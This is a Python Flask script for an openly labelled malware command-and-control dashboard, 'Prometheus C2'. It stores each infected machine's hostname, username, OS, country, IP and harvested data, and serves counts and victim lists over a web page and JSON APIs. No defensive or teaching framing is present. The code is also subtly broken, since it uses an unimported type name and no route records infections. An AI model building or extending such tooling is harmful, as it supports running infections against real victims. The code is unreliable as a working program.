#!/usr/bin/env python3
"""
C2 Dashboard - Real-time Infection Monitoring
"""
import os, sys, json, time, sqlite3, threading, base64, gzip
from datetime import datetime
from flask import Flask, render_template, request, jsonify

app = Flask(__name__)

class C2Database:
    def __init__(self):
        self.db_path = "c2.db"
        self._init_db()
    
    def _init_db(self):
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('''
            CREATE TABLE IF NOT EXISTS infections (
                id INTEGER PRIMARY KEY AUTOINCREMENT,
                hostname TEXT,
                username TEXT,
                os TEXT,
                country TEXT,
                ip TEXT,
                first_seen TEXT,
                last_seen TEXT,
                data TEXT,
                variant_id TEXT
            )
        ''')
        c.execute('''
            CREATE TABLE IF NOT EXISTS stats (
                key TEXT PRIMARY KEY,
                value TEXT
            )
        ''')
        conn.commit()
        conn.close()
    
    def add_infection(self, data: Dict):
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('''
            INSERT INTO infections 
            (hostname, username, os, country, ip, first_seen, last_seen, data, variant_id)
            VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?)
        ''', (
            data.get('hostname', 'unknown'),
            data.get('username', 'unknown'),
            data.get('os', 'unknown'),
            data.get('country', 'unknown'),
            data.get('ip', 'unknown'),
            datetime.now().isoformat(),
            datetime.now().isoformat(),
            json.dumps(data),
            data.get('variant_id', 'unknown')
        ))
        conn.commit()
        conn.close()
    
    def get_stats(self) -> Dict:
        conn = sqlite3.connect(self.db_path)
        c = conn.cursor()
        c.execute('SELECT COUNT(*) FROM infections')
        total = c.fetchone()[0]
        c.execute('SELECT COUNT(DISTINCT hostname) FROM infections')
        unique_hosts = c.fetchone()[0]
        c.execute('SELECT COUNT(*) FROM infections WHERE last_seen > datetime("now", "-1 hour")')
        last_hour = c.fetchone()[0]
        conn.close()
        return {
            'total': total,
            'unique_hosts': unique_hosts,
            'last_hour': last_hour,
        }

db = C2Database()

@app.route('/')
def dashboard():
    stats = db.get_stats()
    return f'''
    <!DOCTYPE html>
    <html>
    <head>
        <title>Prometheus C2 - Dashboard</title>
        <style>
            body {{ background: #0a0a0a; color: #00ff00; font-family: monospace; padding: 20px; }}
            h1 {{ color: #ff6600; }}
            .stat {{ display: inline-block; margin: 20px; padding: 20px; border: 1px solid #00ff00; }}
            .number {{ font-size: 48px; font-weight: bold; }}
            .label {{ font-size: 14px; color: #888; }}
        </style>
    </head>
    <body>
        <h1>🔥 PROMETHEUS C2</h1>
        <h2>Infection Dashboard</h2>
        <div class="stat"><div class="number">{stats['total']}</div><div class="label">Total Infections</div></div>
        <div class="stat"><div class="number">{stats['unique_hosts']}</div><div class="label">Unique Hosts</div></div>
        <div class="stat"><div class="number">{stats['last_hour']}</div><div class="label">Last Hour</div></div>
        <p>Last updated: {datetime.now().isoformat()}</p>
    </body>
    </html>
    '''

@app.route('/api/stats')
def api_stats():
    return jsonify(db.get_stats())

@app.route('/api/infections')
def api_infections():
    conn = sqlite3.connect(db.db_path)
    c = conn.cursor()
    c.execute('SELECT hostname, username, os, first_seen FROM infections ORDER BY id DESC LIMIT 100')
    rows = c.fetchall()
    conn.close()
    return jsonify([{
        'hostname': r[0],
        'username': r[1],
        'os': r[2],
        'first_seen': r[3]
    } for r in rows])

def main():
    print("[*] Starting C2 Dashboard on port 8080")
    app.run(host='0.0.0.0', port=8080, debug=False)

if __name__ == "__main__":
    main()
